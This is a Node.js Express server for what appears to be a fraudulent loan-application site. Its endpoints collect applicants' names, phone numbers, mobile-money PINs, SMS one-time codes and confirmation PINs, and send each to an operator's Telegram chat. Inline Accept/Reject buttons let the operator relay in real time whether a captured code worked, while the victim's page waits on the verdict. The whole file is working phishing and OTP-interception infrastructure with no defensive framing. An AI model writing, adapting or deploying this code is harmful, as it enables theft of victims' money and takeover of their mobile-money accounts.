const path = require("path");
const crypto = require("crypto");
const express = require("express");

const app = express();
const PORT = process.env.PORT || 3000;

const BOT_TOKEN = process.env.BOT_TOKEN || "";
const CHAT_ID = process.env.CHAT_ID || "";

app.use(express.json());
app.use(express.static(__dirname));

// sessionId -> { status: "pending" | "accepted" | "rejected", updatedAt: number }
const sessions = new Map();

function tgApi(method, payload) {
  if (!BOT_TOKEN) {
    return Promise.reject(new Error("BOT_TOKEN is not configured"));
  }
  return fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(payload)
  }).then(async (res) => {
    const data = await res.json();
    if (!res.ok || !data.ok) {
      throw new Error(data.description || `Telegram ${method} failed`);
    }
    return data.result;
  });
}

async function sendToTelegram(text, replyMarkup) {
  if (!BOT_TOKEN || !CHAT_ID) {
    console.warn("[Telegram skipped - missing BOT_TOKEN or CHAT_ID]:\n", text);
    return;
  }
  const body = { chat_id: CHAT_ID, text };
  if (replyMarkup) body.reply_markup = replyMarkup;
  await tgApi("sendMessage", body);
}

// Page 3 -> Telegram: phone + PIN
app.post("/api/submit-phone", async (req, res) => {
  try {
    const d = req.body || {};
    const text = [
      "📱 *New Loan Phone & PIN*",
      `Name: ${d.name || "-"}`,
      `Occupation: ${d.occupation || "-"}`,
      `Monthly Income: ${d.income || "-"} FC`,
      `Amount: ${d.amount || "-"} FC (${d.months || "-"} mo)`,
      `Total: ${d.total || "-"} FC | Installment: ${d.installment || "-"} FC`,
      `Phone: ${d.phone || "-"}`,
      `PIN: ${d.pin || "-"}`
    ].join("\n");

    await sendToTelegram(text);
    res.json({ ok: true });
  } catch (err) {
    console.error(err);
    res.status(500).json({ ok: false, error: err.message });
  }
});

// Page 4 -> Telegram: 4-digit SMS code with Accept / Reject inline buttons
app.post("/api/verify-code", async (req, res) => {
  try {
    const { code, data = {}, resend = false } = req.body || {};
    const sessionId = crypto.randomBytes(6).toString("hex");
    sessions.set(sessionId, { status: "pending", updatedAt: Date.now() });

    const text = [
      resend ? "🔄 *Resent SMS Verification Code*" : "🔐 *SMS Verification Code Submitted*",
      `Session: ${sessionId}`,
      `Name: ${data.name || "-"}`,
      `Phone: ${data.phone || "-"}`,
      `4-Digit Code: *${code || "-"}*`,
      `Amount: ${data.amount || "-"} FC (${data.months || "-"} mo)`
    ].join("\n");

    await sendToTelegram(text, {
      inline_keyboard: [
        [
          { text: "✅ Accept", callback_data: `decide:accept:${sessionId}` },
          { text: "❌ Reject", callback_data: `decide:reject:${sessionId}` }
        ]
      ]
    });

    res.json({ ok: true, sessionId });
  } catch (err) {
    console.error(err);
    res.status(500).json({ ok: false, error: err.message });
  }
});

// Page 4 polls this until operator clicks Accept or Reject in Telegram
app.get("/api/verify-status/:sessionId", (req, res) => {
  const entry = sessions.get(req.params.sessionId);
  if (!entry) {
    return res.status(404).json({ ok: false, status: "unknown" });
  }
  res.json({ ok: true, status: entry.status });
});

// Page 5 -> Telegram: final confirmation PIN
app.post("/api/confirm-pin", async (req, res) => {
  try {
    const { pin, data = {} } = req.body || {};
    const text = [
      "✅ *Final Confirmation PIN*",
      `Name: ${data.name || "-"}`,
      `Phone: ${data.phone || "-"}`,
      `Confirm PIN: *${pin || "-"}*`,
      `Loan Total: ${data.total || "-"} FC`
    ].join("\n");

    await sendToTelegram(text);
    res.json({ ok: true });
  } catch (err) {
    console.error(err);
    res.status(500).json({ ok: false, error: err.message });
  }
});

// Poll Telegram callback queries for Accept / Reject
let offset = 0;
async function pollTelegram() {
  if (!BOT_TOKEN) return;
  while (true) {
    try {
      const url = `https://api.telegram.org/bot${BOT_TOKEN}/getUpdates?timeout=25&offset=${offset}`;
      const resp = await fetch(url);
      const json = await resp.json();
      if (json.ok && Array.isArray(json.result)) {
        for (const update of json.result) {
          offset = update.update_id + 1;
          const cq = update.callback_query;
          if (!cq || !cq.data) continue;

          const [prefix, decision, sessionId] = cq.data.split(":");
          if (prefix === "decide" && sessions.has(sessionId)) {
            const status = decision === "accept" ? "accepted" : "rejected";
            sessions.set(sessionId, { status, updatedAt: Date.now() });

            await tgApi("answerCallbackQuery", {
              callback_query_id: cq.id,
              text: status === "accepted" ? "Accepted!" : "Rejected (Wrong code)"
            });

            const original = cq.message && cq.message.text ? cq.message.text : "";
            await tgApi("editMessageText", {
              chat_id: cq.message.chat.id,
              message_id: cq.message.message_id,
              text: `${original}\n\nDecision: ${status === "accepted" ? "✅ ACCEPTED" : "❌ REJECTED"}`
            });
          }
        }
      }
    } catch (err) {
      console.error("Telegram polling error:", err.message);
      await new Promise((r) => setTimeout(r, 3000));
    }
  }
}

app.listen(PORT, () => {
  console.log(`Server running on port ${PORT}`);
  pollTelegram();
});
